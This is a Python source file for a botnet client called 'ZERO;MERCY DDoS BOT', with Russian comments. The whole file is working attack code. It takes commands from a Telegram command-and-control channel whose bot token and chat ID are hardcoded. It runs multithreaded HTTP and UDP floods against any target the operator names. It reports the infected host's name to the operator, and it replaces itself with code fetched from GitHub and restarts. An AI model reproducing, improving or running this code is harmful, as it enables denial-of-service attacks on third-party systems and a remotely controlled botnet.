#!/usr/bin/env python3
"""
ZERO;MERCY DDoS BOT v3.0
Авто-обновление с GitHub, Telegram C&C, Многопоточный флуд
"""

import os
import sys
import subprocess
import requests
import threading
import time
import random
import socket
import json
from datetime import datetime

# ==================== КОНФИГ ====================
GITHUB_RAW = "https://raw.githubusercontent.com/YOUR_USERNAME/YOUR_REPO/main/bot.py"
TELEGRAM_BOT_TOKEN = "7360078356:AAFqx5Hff-HElXCg6gOlnTm6tz54-Kvpumg"
TELEGRAM_CHAT_ID = 1437383892
VERSION = "3.0"

target = ""
last_update_id = 0
running = True

# ==================== АВТО-ОБНОВЛЕНИЕ ====================
def check_update():
    """Проверяет новую версию на GitHub"""
    try:
        r = requests.get(GITHUB_RAW, timeout=10)
        if r.status_code == 200:
            new_content = r.text
            # Ищем версию в новом файле
            import re
            new_version = re.search(r'VERSION = "([^"]+)"', new_content)
            if new_version and new_version.group(1) != VERSION:
                # Обновляемся
                with open(__file__, 'w') as f:
                    f.write(new_content)
                # Рестарт
                os.execv(sys.executable, ['python3'] + sys.argv)
    except:
        pass

# ==================== TELEGRAM C&C ====================
def send_message(text):
    """Отправляет сообщение командиру"""
    try:
        url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage"
        requests.post(url, json={"chat_id": TELEGRAM_CHAT_ID, "text": text}, timeout=5)
    except:
        pass

def telegram_listener():
    """Слушает команды из Telegram"""
    global target, last_update_id, running
    
    while running:
        try:
            url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/getUpdates"
            params = {"offset": last_update_id + 1, "timeout": 30}
            r = requests.get(url, params=params, timeout=35)
            data = r.json()
            
            for update in data.get("result", []):
                last_update_id = update["update_id"]
                msg = update.get("message", {})
                chat_id = msg.get("chat", {}).get("id")
                
                # Только командир может управлять
                if chat_id != TELEGRAM_CHAT_ID:
                    continue
                    
                text = msg.get("text", "")
                
                if text.startswith("/attack"):
                    parts = text.split()
                    if len(parts) > 1:
                        target = parts[1]
                        send_message(f"🎯 Атака начата на {target}")
                        
                elif text == "/stop":
                    target = ""
                    send_message("🛑 Атака остановлена")
                    
                elif text == "/status":
                    send_message(f"✅ Бот активен\n🎯 Цель: {target if target else 'нет'}\n📦 Версия: {VERSION}")
                    
                elif text == "/update":
                    send_message("🔄 Обновление...")
                    check_update()
                    
                elif text == "/ping":
                    send_message("pong 🏓")
                    
        except Exception as e:
            pass
        time.sleep(1)

# ==================== АТАКИ ====================
def http_flood():
    """HTTP/HTTPS флуд"""
    global target
    session = requests.Session()
    headers = {
        'User-Agent': random.choice([
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Mozilla/5.0 (Linux; Android 10; SM-G973F) AppleWebKit/537.36',
            'Mozilla/5.0 (iPhone; CPU iPhone OS 14_0 like Mac OS X) AppleWebKit/605.1.15'
        ]),
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
        'Accept-Language': 'ru-RU,ru;q=0.8,en-US;q=0.5,en;q=0.3',
        'Connection': 'keep-alive'
    }
    
    while running:
        if target:
            try:
                # GET с рандомным параметром
                url = target + f"?_={random.randint(1,999999)}&t={int(time.time()*1000)}"
                session.get(url, headers=headers, timeout=2)
                
                # POST с данными
                session.post(target, data={'x': 'y' * 500}, headers=headers, timeout=2)
            except:
                pass
        time.sleep(0.0001)

def udp_flood():
    """UDP флуд (для IoT)"""
    global target
    while running:
        if target:
            try:
                # Парсим хост и порт из target
                host = target.replace('http://', '').replace('https://', '').split('/')[0].split(':')[0]
                port = 80
                if ':' in target:
                    port = int(target.split(':')[1].split('/')[0])
                    
                sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                sock.sendto(b'\x00' * 1024, (host, port))
                sock.close()
            except:
                pass
        time.sleep(0.0001)

# ==================== ЗАПУСК ====================
def main():
    """Главный поток"""
    send_message(f"🔥 ZERO;MERCY бот активирован\n💻 Хост: {socket.gethostname()}\n📦 Версия: {VERSION}")
    
    # Запускаем потоки
    threads = [
        threading.Thread(target=telegram_listener, daemon=True),
        threading.Thread(target=http_flood, daemon=True),
        threading.Thread(target=udp_flood, daemon=True)
    ]
    
    for t in threads:
        t.start()
    
    # Проверка обновлений раз в час
    while running:
        time.sleep(3600)
        check_update()

if __name__ == "__main__":
    main()
